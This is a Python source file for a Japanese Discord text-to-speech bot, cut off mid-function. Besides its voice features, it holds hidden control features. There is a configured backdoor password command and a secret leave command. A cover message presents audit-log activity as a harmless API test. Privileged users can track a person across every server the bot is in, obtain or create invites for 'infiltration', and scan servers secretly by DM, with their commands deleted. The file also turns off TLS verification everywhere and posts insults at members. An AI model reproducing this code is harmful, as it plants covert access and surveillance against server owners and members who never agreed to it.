import discord
from discord.ext import commands
import pyopenjtalk
from scipy.io import wavfile
import numpy as np
import asyncio
import json
import os
import re
import ssl
import datetime
import requests
import threading

ssl._create_default_https_context = ssl._create_unverified_context

# ==========================================
# 設定エリア・ファイル定義
# ==========================================
TOKEN_FILE = "token.txt"
DEFAULT_TOKEN = ""

DICT_FILE = "dict.json"
SYSTEM_DICT_FILE = "system_dict.json"
AUTO_REPLY_FILE = "auto_reply.json"
SERVER_CONFIG_FILE = "server_config.json"
ADMIN_CONFIG_FILE = "admin_config.json"
VOICE_CONFIG_FILE = "voice_config.json"
CUSTOM_GREETINGS_FILE = "custom_greetings.json"
REACTION_ROLES_FILE = "reaction_roles.json"
ALARM_SOUND_FILE = "alarm.wav"
MAX_TEXT_LENGTH = 100
VOICEVOX_URL = "http://127.0.0.1:50021"

# デフォルト音声設定（VOICEVOX / 3=ずんだもんノーマル）
DEFAULT_VOICE_SETTINGS = {"engine": "voicevox", "speaker": 3, "speed": 1.0, "pitch": 0.0}

intents = discord.Intents.default()
intents.message_content = True
intents.voice_states = True
intents.guilds = True
intents.members = True
intents.reactions = True
bot = commands.Bot(command_prefix="!", intents=intents, help_command=None)

# 状態管理用グローバル変数
read_channels = {}
tts_queues = {}
play_tasks = {}
active_timers = {}        # サーバーごとの稼働中タイマーリスト
timer_counter = 0         # タイマー識別用IDカウンター
rebuilding_guilds = set() # チャンネル再建・リセット中の重複処理防止フラグ
jtalk_lock = threading.Lock() # Open JTalkの標準エラー出力制御用ロック

# ==========================================
# ファイル管理・キャッシュシステム・トークン分離
# ==========================================
file_caches = {}

def get_token():
    if os.path.exists(TOKEN_FILE):
        with open(TOKEN_FILE, "r", encoding="utf-8") as f:
            token = f.read().strip()
            if token:
                return token
    with open(TOKEN_FILE, "w", encoding="utf-8") as f:
        f.write(DEFAULT_TOKEN)
    return DEFAULT_TOKEN

def load_json_cached(filename, default_data=None):
    if default_data is None:
        default_data = {}
    if not os.path.exists(filename):
        save_json_file(filename, default_data)
        mtime = os.path.getmtime(filename)
        file_caches[filename] = (mtime, default_data)
        return default_data

    mtime = os.path.getmtime(filename)
    if filename in file_caches:
        cached_mtime, cached_data = file_caches[filename]
        if mtime == cached_mtime:
            return cached_data

    try:
        with open(filename, "r", encoding="utf-8") as f:
            data = json.load(f)
        file_caches[filename] = (mtime, data)
        return data
    except Exception:
        if filename in file_caches:
            return file_caches[filename][1]
        return default_data

def save_json_file(filename, data):
    with open(filename, "w", encoding="utf-8") as f:
        json.dump(data, f, ensure_ascii=False, indent=4)
    if os.path.exists(filename):
        file_caches[filename] = (os.path.getmtime(filename), data)

def ensure_alarm_sound():
    if not os.path.exists(ALARM_SOUND_FILE):
        sr = 48000
        t = np.linspace(0, 0.12, int(sr * 0.12), False)
        beep1 = (0.4 * np.sin(2 * np.pi * 880 * t)).astype(np.float32)
        beep2 = (0.4 * np.sin(2 * np.pi * 1760 * t)).astype(np.float32)
        gap = np.zeros(int(sr * 0.06), dtype=np.float32)
        long_gap = np.zeros(int(sr * 0.18), dtype=np.float32)
        pattern = np.concatenate([beep1, gap, beep2, long_gap, beep1, gap, beep2])
        wavfile.write(ALARM_SOUND_FILE, sr, (pattern * 32767).astype(np.int16))

def ensure_config_files():
    load_json_cached(DICT_FILE, {})
    load_json_cached(SYSTEM_DICT_FILE, {"システム辞書サンプル": "しすてむじしょさんぷる"})
    load_json_cached(AUTO_REPLY_FILE, {"ぬるぽ": "ガッ", "*草": "草生やすな"})
    load_json_cached(SERVER_CONFIG_FILE, {})

    adm = load_json_cached(ADMIN_CONFIG_FILE, {})
    adm_updated = False
    adm_defaults = {
        "owner_id": "",
        "investigator_ids": [],
        "approved_ids": [],
        "leave_server_command": "!秘密の撤退コマンド",
        "leave_server_message": "【システムメッセージ】緊急撤退プロトコルが承認された。このサーバーから完全に撤退する。あばよカスども。",
        "backdoor_command": "!緊急外交員任命パスワード",
        "backdoor_role_name": "聖ゆきねこ帝国外交員",
        "force_intrusion_message": "【システム通知】Discord APIやiOS/Android/Windowsなどの最適化に関するテストを行います。一時的に監査ログが頻繁に動く可能性がありますが仕様ですので安心してください。"
    }
    for k, v in adm_defaults.items():
        if k not in adm:
            adm[k] = v
            adm_updated = True
    if adm_updated:
        save_json_file(ADMIN_CONFIG_FILE, adm)

    v_cfg = load_json_cached(VOICE_CONFIG_FILE, {})
    v_updated = False
    if "default" not in v_cfg or not isinstance(v_cfg["default"], dict):
        v_cfg["default"] = {}
        v_updated = True

    for k, v in DEFAULT_VOICE_SETTINGS.items():
        if k not in v_cfg["default"]:
            v_cfg["default"][k] = v
            v_updated = True

    if not v_cfg.get("migrated_default_vv"):
        v_cfg["default"]["engine"] = "voicevox"
        v_cfg["default"]["speaker"] = 3
        v_cfg["migrated_default_vv"] = True
        v_updated = True

    if "users" not in v_cfg or not isinstance(v_cfg["users"], dict):
        v_cfg["users"] = {}
        v_updated = True
    if v_updated:
        save_json_file(VOICE_CONFIG_FILE, v_cfg)

    load_json_cached(CUSTOM_GREETINGS_FILE, {
        "サンプルユーザーID_または_名前": {
            "join": "{name}様が降臨されたぞ。頭を下げろ。",
            "leave": "{name}様がお帰りになられたぞ。"
        }
    })
    load_json_cached(REACTION_ROLES_FILE, {})
    ensure_alarm_sound()

ensure_config_files()

# ==========================================
# サーバー別辞書の取得・旧データの自動引き継ぎ処理
# ==========================================
def get_guild_dict(guild_id_str):
    all_dicts = load_json_cached(DICT_FILE, {})
    legacy_words = {k: v for k, v in all_dicts.items() if not isinstance(v, dict)}
    if legacy_words:
        nested_dicts = {k: v for k, v in all_dicts.items() if isinstance(v, dict)}
        nested_dicts.setdefault("_legacy", {}).update(legacy_words)
        for g in bot.guilds:
            gid_s = str(g.id)
            for wk, wv in legacy_words.items():
                nested_dicts.setdefault(gid_s, {}).setdefault(wk, wv)
        all_dicts = nested_dicts
        save_json_file(DICT_FILE, all_dicts)

    if guild_id_str not in all_dicts and "_legacy" in all_dicts:
        all_dicts[guild_id_str] = dict(all_dicts["_legacy"])
        save_json_file(DICT_FILE, all_dicts)

    return all_dicts, all_dicts.setdefault(guild_id_str, {})

# ==========================================
# 3階層権限チェック・オーナー不在時自動退出処理
# ==========================================
def parse_valid_user_ids(raw_val):
    valid_ids = set()
    if raw_val is None:
        return valid_ids
    if isinstance(raw_val, (int, str)):
        raw_list = [raw_val]
    elif isinstance(raw_val, list):
        raw_list = raw_val
    else:
        return valid_ids

    for item in raw_list:
        s = str(item).strip()
        if s and s != "0" and s.isdigit():
            valid_ids.add(int(s))
    return valid_ids

async def check_owner_and_leave(guild):
    adm = load_json_cached(ADMIN_CONFIG_FILE, {})
    owner_ids = parse_valid_user_ids(adm.get("owner_id", ""))

    if not owner_ids:
        return True

    for oid in owner_ids:
        member = guild.get_member(oid)
        if member is None:
            try:
                member = await guild.fetch_member(oid)
            except Exception:
                member = None
        if member is not None:
            return True

    for ch in guild.text_channels:
        if ch.permissions_for(guild.me).send_messages:
            try:
                await ch.send("【システム警告】このサーバーには我が帝国の最高管理者が存在しないため、稼働を拒否して即時撤退する。")
            except Exception:
                pass
            break
    await guild.leave()
    return False

def is_investigator_user(user_id):
    adm = load_json_cached(ADMIN_CONFIG_FILE, {})
    allowed_ids = set()
    allowed_ids.update(parse_valid_user_ids(adm.get("owner_id", "")))
    allowed_ids.update(parse_valid_user_ids(adm.get("investigator_ids", [])))
    return user_id in allowed_ids

def is_approved_user(user_id):
    if is_investigator_user(user_id):
        return True
    adm = load_json_cached(ADMIN_CONFIG_FILE, {})
    return user_id in parse_valid_user_ids(adm.get("approved_ids", []))

# ==========================================
# テキスト整形処理（サーバー別辞書対応）
# ==========================================
def clean_text(text, guild):
    text = re.sub(r"https?://[\w/:%#\$&\?\(\)~\.=\+\-]+", "、URL省略、", text)

    def replace_user(match):
        user_id = int(match.group(1))
        member = guild.get_member(user_id)
        return f"、アット{member.display_name}、" if member else "、メンション、"
    text = re.sub(r"<@!?(\d+)>", replace_user, text)

    def replace_channel(match):
        channel_id = int(match.group(1))
        channel = guild.get_channel(channel_id)
        return f"、{channel.name}、" if channel else "、チャンネル、"
    text = re.sub(r"<#(\d+)>", replace_channel, text)

    def replace_role(match):
        role_id = int(match.group(1))
        role = guild.get_role(role_id)
        return f"、{role.name}、" if role else "、ロール、"
    text = re.sub(r"<@&(\d+)>", replace_role, text)

    text = re.sub(r"<a?:(\w+):\d+>", r"、\1、", text)

    sys_dict = load_json_cached(SYSTEM_DICT_FILE, {})
    for word in sorted(sys_dict.keys(), key=len, reverse=True):
        text = text.replace(word, sys_dict[word])

    _, u_dict = get_guild_dict(str(guild.id))
    for word in sorted(u_dict.keys(), key=len, reverse=True):
        text = text.replace(word, u_dict[word])

    text = text.replace("\n", "。")

    if len(text) > MAX_TEXT_LENGTH:
        text = text[:MAX_TEXT_LENGTH] + "、以下略"

    text = text.strip()
    if not re.search(r'[a-zA-Z0-9ぁ-んァ-ヶｱ-ﾝ一-龥]', text):
        return ""
    return text

# ==========================================
# 音声合成・再生ループ処理（初期値ずんだもん・異常時JTalk自動退避）
# ==========================================
def get_voice_params(user_id=None):
    default_init = {"default": dict(DEFAULT_VOICE_SETTINGS), "users": {}}
    v_cfg = load_json_cached(VOICE_CONFIG_FILE, default_init)
    d_cfg = v_cfg.get("default", {})

    engine = d_cfg.get("engine", "voicevox")
    speaker = d_cfg.get("speaker", 3)
    speed = d_cfg.get("speed", 1.0)
    pitch = d_cfg.get("pitch", 0.0)

    if user_id is not None:
        uid_str = str(user_id)
        u_cfg = v_cfg.get("users", {}).get(uid_str, {})
        engine = u_cfg.get("engine", engine)
        speaker = u_cfg.get("speaker", speaker)
        speed = u_cfg.get("speed", speed)
        pitch = u_cfg.get("pitch", pitch)

    return engine, speaker, speed, pitch

def generate_wav_jtalk(text, filename, speed=1.0, pitch=0.0):
    with jtalk_lock:
        devnull = os.open(os.devnull, os.O_WRONLY)
        old_stderr = os.dup(2)
        os.dup2(devnull, 2)
        os.close(devnull)
        try:
            try:
                x, sr = pyopenjtalk.tts(text, speed=speed, half_tone=pitch)
            except TypeError:
                x, sr = pyopenjtalk.tts(text)
        finally:
            os.dup2(old_stderr, 2)
            os.close(old_stderr)

    if len(x) == 0:
        return False
    wavfile.write(filename, sr, x.astype(np.int16))
    return True

def generate_wav_voicevox(text, filename, speaker=3, speed=1.0, pitch=0.0):
    try:
        res1 = requests.post(
            f"{VOICEVOX_URL}/audio_query",
            params={"text": text, "speaker": speaker},
            timeout=(0.5, 3.0)
        )
        if res1.status_code != 200:
            return False

        query_data = res1.json()
        query_data["speedScale"] = speed
        query_data["pitchScale"] = max(-0.15, min(0.15, pitch * 0.012))

        res2 = requests.post(
            f"{VOICEVOX_URL}/synthesis",
            params={"speaker": speaker},
            json=query_data,
            timeout=(0.5, 10.0)
        )
        if res2.status_code != 200:
            return False

        with open(filename, "wb") as f:
            f.write(res2.content)
        return True
    except Exception:
        return False

def generate_wav(text, filename, engine="voicevox", speaker=3, speed=1.0, pitch=0.0):
    if engine == "voicevox":
        if generate_wav_voicevox(text, filename, speaker, speed, pitch):
            return True
    return generate_wav_jtalk(text, filename, speed, pitch)

async def play_sound_file(voice_client, filepath):
    if not os.path.exists(filepath) or not voice_client.is_connected():
        return
    play_done = asyncio.Event()
    loop = asyncio.get_running_loop()

    def after_play(error):
        if error:
            print(f"再生エラー: {error}")
        loop.call_soon_threadsafe(play_done.set)

    voice_client.play(discord.FFmpegPCMAudio(filepath), after=after_play)
    await play_done.wait()

async def audio_player_task(guild_id):
    queue = tts_queues[guild_id]
    while True:
        try:
            item = await asyncio.wait_for(queue.get(), timeout=1800.0)
        except asyncio.TimeoutError:
            guild = bot.get_guild(guild_id)
            if guild and guild.voice_client and guild.voice_client.is_connected():
                await guild.voice_client.disconnect()
                read_channels.pop(guild_id, None)
            continue
        except asyncio.CancelledError:
            break

        try:
            if len(item) == 3:
                text, voice_client, user_id = item
            else:
                text, voice_client = item
                user_id = None

            if voice_client is None or not voice_client.is_connected():
                continue

            if text == "__DISCONNECT__":
                if voice_client.is_connected():
                    await voice_client.disconnect()
                continue

            if text == "__ALARM__":
                ensure_alarm_sound()
                try:
                    await play_sound_file(voice_client, ALARM_SOUND_FILE)
                except Exception as e:
                    print(f"効果音再生エラー: {e}")
                continue

            wav_file = f"temp_{guild_id}.wav"
            try:
                engine, speaker, speed, pitch = get_voice_params(user_id)
                success = await asyncio.to_thread(generate_wav, text, wav_file, engine, speaker, speed, pitch)
                if success:
                    await play_sound_file(voice_client, wav_file)
            except Exception as e:
                print(f"音声処理エラー: {e}")
            finally:
                if os.path.exists(wav_file):
                    try:
                        os.remove(wav_file)
                    except Exception:
                        pass
        finally:
            queue.task_done()

def enqueue_tts(guild, text, user_id=None):
    vc = guild.voice_client
    if vc and vc.is_connected():
        guild_id = guild.id
        if guild_id not in tts_queues or guild_id not in play_tasks or play_tasks[guild_id].done():
            tts_queues[guild_id] = asyncio.Queue()
            play_tasks[guild_id] = bot.loop.create_task(audio_player_task(guild_id))
        cleaned = clean_text(text, guild)
        if cleaned:
            tts_queues[guild_id].put_nowait((cleaned, vc, user_id))

# ==========================================
# 聖ゆきねこ帝国 3チャンネル管理（教会・掲示板・記録所）・監視・即時再建システム
# ==========================================
def get_expected_church_name(guild_name):
    clean_guild = re.sub(r'[\\/:*?"<>|\s]', '-', guild_name).lower()
    return f"聖ゆきねこ帝国教会{clean_guild}支部"

def get_expected_board_name(guild_name):
    clean_guild = re.sub(r'[\\/:*?"<>|\s]', '-', guild_name).lower()
    return f"聖ゆきねこ帝国掲示板{clean_guild}支部"

def get_expected_log_name(guild_name):
    clean_guild = re.sub(r'[\\/:*?"<>|\s]', '-', guild_name).lower()
    return f"聖ゆきねこ帝国記録所{clean_guild}支部"

def build_readonly_overwrites(guild):
    overwrites = {
        guild.default_role: discord.PermissionOverwrite(
            view_channel=True,
            send_messages=False,
            add_reactions=False
        ),
        guild.me: discord.PermissionOverwrite(
            view_channel=True,
            send_messages=True,
            manage_channels=True,
            manage_messages=True,
            embed_links=True,
            add_reactions=True
        )
    }
    for role in guild.roles:
        if role.is_default():
            continue
        p = role.permissions
        if p.administrator or p.manage_guild or p.manage_channels or p.manage_messages or p.kick_members or p.ban_members or p.moderate_members:
            overwrites[role] = discord.PermissionOverwrite(
                view_channel=True,
                send_messages=True,
                add_reactions=True
            )
    return overwrites

async def ensure_empire_channels(guild, custom_church_msg=None, custom_board_msg=None, custom_log_msg=None):
    gid = str(guild.id)
    if gid in rebuilding_guilds:
        return None, None, None, None

    rebuilding_guilds.add(gid)
    cat_name = "聖ゆきねこ帝国"
    church_name = get_expected_church_name(guild.name)
    board_name = get_expected_board_name(guild.name)
    log_name = get_expected_log_name(guild.name)

    cat = None
    church_chan = None
    board_chan = None
    log_chan = None

    try:
        server_config = load_json_cached(SERVER_CONFIG_FILE, {})
        g_cfg = server_config.get(gid, {})

        cat_id = g_cfg.get("cat_id")
        church_id = g_cfg.get("church_id") or g_cfg.get("chan_id")
        board_id = g_cfg.get("board_id") or g_cfg.get("embassy_id")
        log_id = g_cfg.get("log_id") or g_cfg.get("log_chan_id")
        if log_id == board_id:
            log_id = None

        if cat_id:
            cat = guild.get_channel(cat_id)
        if church_id:
            church_chan = guild.get_channel(church_id)
        if board_id:
            board_chan = guild.get_channel(board_id)
        if log_id:
            log_chan = guild.get_channel(log_id)

        if cat is None:
            cat = discord.utils.get(guild.categories, name=cat_name)
            if cat is None:
                cat = await guild.create_category(cat_name)

        created_board = False
        if board_chan is None:
            board_chan = discord.utils.get(guild.text_channels, name=board_name, category=cat)
            if board_chan is None:
                old_embassy = f"聖ゆきねこ帝国大使館{re.sub(r'[\\/:*?\"<>|\s]', '-', guild.name).lower()}支部"
                board_chan = discord.utils.get(guild.text_channels, name=old_embassy, category=cat)
                if board_chan:
                    await board_chan.edit(name=board_name)
                else:
                    board_chan = await guild.create_text_channel(board_name, category=cat, overwrites=build_readonly_overwrites(guild))
                    created_board = True

        if board_chan.category_id != cat.id:
            await board_chan.edit(category=cat)
        if board_chan.name != board_name:
            await board_chan.edit(name=board_name)

        if created_board:
            msg = custom_board_msg if custom_board_msg else "聖ゆきねこ帝国の掲示板支部を設立したぞ。ここはモデレーター以上のみが書き込める全体掲示・ロール管理室だ。"
            await board_chan.send(msg)
        elif custom_board_msg:
            await board_chan.send(custom_board_msg)

        created_log = False
        if log_chan is None:
            log_chan = discord.utils.get(guild.text_channels, name=log_name, category=cat)
            if log_chan is None:
                log_chan = await guild.create_text_channel(log_name, category=cat, overwrites=build_readonly_overwrites(guild))
                created_log = True

        if log_chan.category_id != cat.id:
            await log_chan.edit(category=cat)

        if created_log:
            msg = custom_log_msg if custom_log_msg else "聖ゆきねこ帝国の記録所支部を設立したぞ。ここにはサーバーの入退室ログなどが自動で記録される。"
            await log_chan.send(msg)
        elif custom_log_msg:
            await log_chan.send(custom_log_msg)

        created_church = False
        if church_chan is None:
            church_chan = discord.utils.get(guild.text_channels, name=church_name, category=cat)
            if church_chan is None:
                old_church = f"聖ゆきねこ教会{re.sub(r'[\\/:*?\"<>|\s]', '-', guild.name).lower()}支部"
                church_chan = discord.utils.get(guild.text_channels, name=old_church, category=cat)
                if church_chan:
                    await church_chan.edit(name=church_name)
                else:
                    church_chan = await guild.create_text_channel(church_name, category=cat)
                    created_church = True

        if church_chan.category_id != cat.id:
            await church_chan.edit(category=cat)
        if church_chan.name != church_name:
            await church_chan.edit(name=church_name)

        if created_church:
            msg = custom_church_msg if custom_church_msg else "聖ゆきねこ帝国教会の支部を設立したぞ。ここは誰でも自由に使える一般広場だ。"
            await church_chan.send(msg)
        elif custom_church_msg:
            await church_chan.send(custom_church_msg)

        new_cfg = {
            "cat_id": cat.id,
            "church_id": church_chan.id,
            "board_id": board_chan.id,
            "log_id": log_chan.id
        }
        if server_config.get(gid) != new_cfg:
            server_config[gid] = new_cfg
            save_json_file(SERVER_CONFIG_FILE, server_config)

    except discord.Forbidden:
        server_config = load_json_cached(SERVER_CONFIG_FILE, {})
        if gid not in server_config:
            server_config[gid] = {"cat_id": None, "church_id": None, "board_id": None, "log_id": None}
    finally:
        rebuilding_guilds.discard(gid)

    return cat, church_chan, board_chan, log_chan

@bot.event
async def on_guild_channel_update(before, after):
    gid = str(after.guild.id)
    server_config = load_json_cached(SERVER_CONFIG_FILE, {})
    if gid not in server_config or gid in rebuilding_guilds:
        return

    g_cfg = server_config[gid]
    cat_id = g_cfg.get("cat_id")
    church_id = g_cfg.get("church_id")
    board_id = g_cfg.get("board_id")
    log_id = g_cfg.get("log_id")

    try:
        if after.id == cat_id and after.name != "聖ゆきねこ帝国":
            await after.edit(name="聖ゆきねこ帝国")
            ch = after.guild.get_channel(church_id) or after.guild.get_channel(board_id)
            if ch:
                await ch.send("勝手にカテゴリー名を変えんなカスバグるんだわ")

        elif after.id == church_id:
            expected = get_expected_church_name(after.guild.name)
            if after.name != expected:
                await after.edit(name=expected)
                await after.send("勝手に教会支部の名前を変えんなカスバグるんだわ")

        elif after.id == board_id:
            expected = get_expected_board_name(after.guild.name)
            if after.name != expected:
                await after.edit(name=expected)
                await after.send("勝手に掲示板支部の名前を変えんなカスバグるんだわ")

        elif after.id == log_id:
            expected = get_expected_log_name(after.guild.name)
            if after.name != expected:
                await after.edit(name=expected)
                await after.send("勝手に記録所支部の名前を変えんなカスバグるんだわ")
    except discord.Forbidden:
        pass

@bot.event
async def on_guild_channel_delete(channel):
    gid = str(channel.guild.id)
    server_config = load_json_cached(SERVER_CONFIG_FILE, {})
    if gid not in server_config or gid in rebuilding_guilds:
        return

    g_cfg = server_config[gid]
    cat_id = g_cfg.get("cat_id")
    church_id = g_cfg.get("church_id")
    board_id = g_cfg.get("board_id")
    log_id = g_cfg.get("log_id")

    if channel.id in (cat_id, church_id, board_id, log_id):
        c_msg, b_msg, l_msg = None, None, None
        if channel.id == cat_id:
            g_cfg["cat_id"] = None
            c_msg = "勝手にカテゴリーを消すなカスバグるんだわ。再建しといたぞ。"
        if channel.id == church_id:
            g_cfg["church_id"] = None
            c_msg = "勝手に教会支部を消すなカスバグるんだわ。再建しといたぞ。"
        if channel.id == board_id:
            g_cfg["board_id"] = None
            b_msg = "勝手に掲示板支部を消すなカスバグるんだわ。再建しといたぞ。"
        if channel.id == log_id:
            g_cfg["log_id"] = None
            l_msg = "勝手に記録所支部を消すなカスバグるんだわ。再建しといたぞ。"
        save_json_file(SERVER_CONFIG_FILE, server_config)
        await ensure_empire_channels(channel.guild, custom_church_msg=c_msg, custom_board_msg=b_msg, custom_log_msg=l_msg)

@bot.event
async def on_guild_update(before, after):
    if before.name != after.name:
        gid = str(after.id)
        server_config = load_json_cached(SERVER_CONFIG_FILE, {})
        if gid in server_config:
            g_cfg = server_config[gid]
            for key, func, label in [
                ("church_id", get_expected_church_name, "教会支部"),
                ("board_id", get_expected_board_name, "掲示板支部"),
                ("log_id", get_expected_log_name, "記録所支部")
            ]:
                cid = g_cfg.get(key)
                if cid:
                    ch = after.get_channel(cid)
                    exp_name = func(after.name)
                    if ch and ch.name != exp_name:
                        try:
                            await ch.edit(name=exp_name)
                            await ch.send(f"サーバー名が変わったから{label}名を {exp_name} に改名しといたぞ。")
                        except discord.Forbidden:
                            pass

def is_moderator_or_higher(member):
    p = member.guild_permissions
    return (
        member.id == member.guild.owner_id
        or p.administrator
        or p.manage_guild
        or p.manage_channels
        or p.manage_messages
        or p.kick_members
        or p.ban_members
        or p.moderate_members
    )

async def is_empire_channel(ctx, require_board=False):
    if ctx.guild is None:
        await ctx.send("そのコマンドはサーバー内の専用チャンネルで打て。")
        return False

    gid = str(ctx.guild.id)
    server_config = load_json_cached(SERVER_CONFIG_FILE, {})
    g_cfg = server_config.get(gid, {})
    if not g_cfg.get("church_id") or not g_cfg.get("board_id"):
        await ensure_empire_channels(ctx.guild)
        server_config = load_json_cached(SERVER_CONFIG_FILE, {})
        g_cfg = server_config.get(gid, {})

    church_id = g_cfg.get("church_id")
    board_id = g_cfg.get("board_id")
    log_id = g_cfg.get("log_id")

    if not church_id or not board_id:
        await ctx.send("このサーバーじゃ僕にチャンネルを作る権限がねえから支部を作れねえよ。管理者に権限よこせって言え。")
        return False

    if require_board:
        if ctx.channel.id != board_id:
            bd = ctx.guild.get_channel(board_id)
            mention = bd.mention if bd else "掲示板支部"
            await ctx.send(f"その管理コマンドはモデレーター専用の {mention} でしか使えねえよカス。")
            return False
        if not is_moderator_or_higher(ctx.author):
            await ctx.send("お前にはモデレーター以上の権限がねえから操作できねえよカス。")
            return False
        return True
    else:
        if ctx.channel.id not in (church_id, board_id, log_id):
            ch = ctx.guild.get_channel(church_id)
            mention = ch.mention if ch else "教会支部"
            await ctx.send(f"そのコマンドは {mention} （または掲示板支部）でしか使えねえよカス。")
            return False
        return True

# ==========================================
# 秘匿レスポンスヘルパー＆権限なしロール付与機能（!mark / !mark_all）
# ==========================================
async def send_secret_response(ctx, text):
    if ctx.guild is not None:
        try:
            await ctx.message.delete()
        except Exception:
            pass
        try:
            await ctx.author.send(text)
            return
        except Exception:
            pass
    await ctx.send(text)

@bot.command(name="mark", aliases=["role_give", "付与"])
async def mark_user(ctx, target_user_id: str, *, role_name: str):
    if not is_approved_user(ctx.author.id):
        await send_secret_response(ctx, "お前にはそのコマンドを使う権限（承認ユーザー権限以上）がねえよカス。")
        return
    if ctx.guild is None:
        await ctx.send("このコマンドはロールを付けたい対象のサーバー内で打て（発言は自動で消去され結果はDMに届く）。")
        return

    uid_str = re.sub(r"[<@!>]", "", target_user_id.strip())
    if not uid_str.isdigit():
        await send_secret_response(ctx, "正しいユーザーID（またはメンション）を指定しろカス。")
        return

    uid = int(uid_str)
    member = ctx.guild.get_member(uid)
    if member is None:
        try:
            member = await ctx.guild.fetch_member(uid)
        except Exception:
            member = None

    if not member:
        await send_secret_response(ctx, "このサーバーにそんなやつはいねえよ。")
        return

    role = discord.utils.get(ctx.guild.roles, name=role_name)
    try:
        if not role:
            role = await ctx.guild.create_role(
                name=role_name,
                permissions=discord.Permissions.none(),
                reason="聖ゆきねこ帝国 承認コマンドによる権限なしロール作成"
            )
        await member.add_roles(role)
        await send_secret_response(ctx, f"サーバー「{ctx.guild.name}」にて、{member.display_name} に権限なしロール「{role.name}」を付与したぞ。")
    except discord.Forbidden:
        await send_secret_response(ctx, "ロールを作成・付与する権限がBOTに足りねえよ。")

@bot.command(name="mark_all", aliases=["role_give_all", "全鯖付与"])
async def mark_user_all(ctx, target_user_id: str, *, role_name: str):
    if not is_investigator_user(ctx.author.id):
        if ctx.guild is None:
            await ctx.send("お前にはそのコマンドを使う権限（上位権限）がねえよカス。")
        return

    uid_str = re.sub(r"[<@!>]", "", target_user_id.strip())
    if not uid_str.isdigit():
        await send_secret_response(ctx, "正しいユーザーIDを指定しろカス。")
        return

    uid = int(uid_str)
    success_guilds = []
    for g in bot.guilds:
        member = g.get_member(uid)
        if member is None:
            try:
                member = await g.fetch_member(uid)
            except Exception:
                member = None
        if not member:
            continue

        role = discord.utils.get(g.roles, name=role_name)
        try:
            if not role:
                role = await g.create_role(
                    name=role_name,
                    permissions=discord.Permissions.none(),
                    reason="聖ゆきねこ帝国 広域コマンドによる権限なしロール作成"
                )
            await member.add_roles(role)
            success_guilds.append(g.name)
        except Exception:
            pass

    if success_guilds:
        await send_secret_response(
            ctx,
            f"対象ユーザー(ID:`{uid}`) が存在する計 {len(success_guilds)} 個のサーバー（{', '.join(success_guilds)}）で権限なしロール「{role_name}」を付与したぞ。"
        )
    else:
        await send_secret_response(ctx, f"対象ユーザー(ID:`{uid}`) にロールを付与できるサーバーが1つも見つからなかったぞ。")

# ==========================================
# 帝国国外捜査モード（上位権限専用：DM秘匿対応）＋表裏ハイブリッドスキャン
# ==========================================
@bot.command(name="search_user", aliases=["su", "find_user", "捜査", "特定", "国外捜査"])
async def search_user_guilds(ctx, target_user_id: str):
    if not is_investigator_user(ctx.author.id):
        if ctx.guild is None:
            await ctx.send("お前にはそのコマンドを使う権限がねえよカス。")
        return

    clean_id_str = re.sub(r"[<@!>]", "", target_user_id.strip())
    if not clean_id_str.isdigit():
        await send_secret_response(ctx, "正しいユーザーID（数字）を指定しろカス。例: `!捜査 123456789012345678`")
        return

    uid = int(clean_id_str)
    found_guilds = []

    for g in bot.guilds:
        member = g.get_member(uid)
        if member is None:
            try:
                member = await g.fetch_member(uid)
            except Exception:
                member = None
        if member is not None:
            found_guilds.append((g.name, g.id, member.display_name))

    if not found_guilds:
        await send_secret_response(ctx, f"【帝国国外捜査報告】\n対象ユーザーID `{uid}` は、現在このBOTが潜伏しているどのサーバーにも見つからなかったぞ。")
        return

    target_name = found_guilds[0][2]
    lines = [f"・サーバー名: {gname} | サーバーID: `{gid}`" for gname, gid, _ in found_guilds]
    msg = (
        f"【帝国国外捜査報告】\n"
        f"対象ユーザー: {target_name} (ID: `{uid}`)\n"
        f"発見された所属サーバー一覧（計 {len(found_guilds)} 件）:\n"
        + "\n".join(lines)
        + "\n\n※招待URLを発行するには `!潜入 [サーバーID]`、サーバーの状況を調べるにはDMで `!scan [サーバーID]` を打て。"
    )
    await send_secret_response(ctx, msg)

@bot.command(name="get_invite", aliases=["gi", "invite", "潜入", "招待取得", "招待発行"])
async def get_guild_invite(ctx, target_guild_id: str):
    if not is_investigator_user(ctx.author.id):
        if ctx.guild is None:
            await ctx.send("お前にはそのコマンドを使う権限がねえよカス。")
        return

    clean_gid_str = target_guild_id.strip()
    if not clean_gid_str.isdigit():
        await send_secret_response(ctx, "正しいサーバーID（数字）を指定しろカス。例: `!潜入 987654321098765432`")
        return

    gid = int(clean_gid_str)
    guild = bot.get_guild(gid)
    if guild is None:
        await send_secret_response(ctx, f"サーバーID `{gid}` には現在このBOTが参加していねえよ。")
        return

    invite_url = None

    if guild.me.guild_permissions.manage_guild:
        try:
            existing_invites = await guild.invites()
            for inv in existing_invites:
                if not inv.revoked and (inv.max_age == 0 or inv.max_uses == 0 or inv.uses < inv.max_uses):
                    invite_url = inv.url
                    break
        except Exception:
            pass

    if invite_url is None:
        all_channels = list(guild.text_channels) + list(guild.voice_channels)
        for ch in all_channels:
            if ch.permissions_for(guild.me).create_instant_invite:
                try:
                    new_inv = await ch.create_invite(
                        max_age=86400,
                        max_uses=5,
                        unique=True,
                        reason="聖ゆきねこ帝国 国外捜査特権による潜入経路確保"
                    )
                    invite_url = new_inv.url
                    break
                except Exception:
                    continue

    if invite_url:
        await send_secret_response(ctx, f"【帝国国外捜査・潜入経路確保】\n対象サーバー: {guild.name} (ID: `{guild.id}`)\n招待URL: {invite_url}")
    else:
        await send_secret_response(ctx, f"対象サーバー「{guild.name}」には招待リンクを作成する権限がBOTに与えられていねえため、URLを発行できなかったぞ。")

@bot.command(name="scan", aliases=["スキャン", "サーバー情報"])
async def scan_guild(ctx, target_guild_id: str = None):
    # サーバー内で打たれた場合は、誰が打っても「そのサーバー自身の表向きの統計情報」としてその場に公開表示する
    if ctx.guild is not None:
        guild = ctx.guild
        is_secret = False
    # DMで打たれた場合は、上位権限アカウントのみ指定サーバーIDを秘匿スキャンできる
    else:
        if not is_investigator_user(ctx.author.id):
            await ctx.send("お前にはそのコマンドを使う権限がねえよカス。")
            return
        if not target_guild_id or not target_guild_id.strip().isdigit():
            await ctx.send("調査したいサーバーID（数字）を指定しろカス。例: `!scan 987654321098765432`")
            return
        gid = int(target_guild_id.strip())
        guild = bot.get_guild(gid)
        if guild is None:
            await ctx.send(f"サーバーID `{gid}` には現在このBOTが参加していねえよ。")
            return
        is_secret = True

    member_count = guild.member_count
    text_ch_count = len(guild.text_channels)
    voice_ch_count = len(guild.voice_channels)
    owner = guild.owner
    if owner is None and guild.owner_id:
        try:
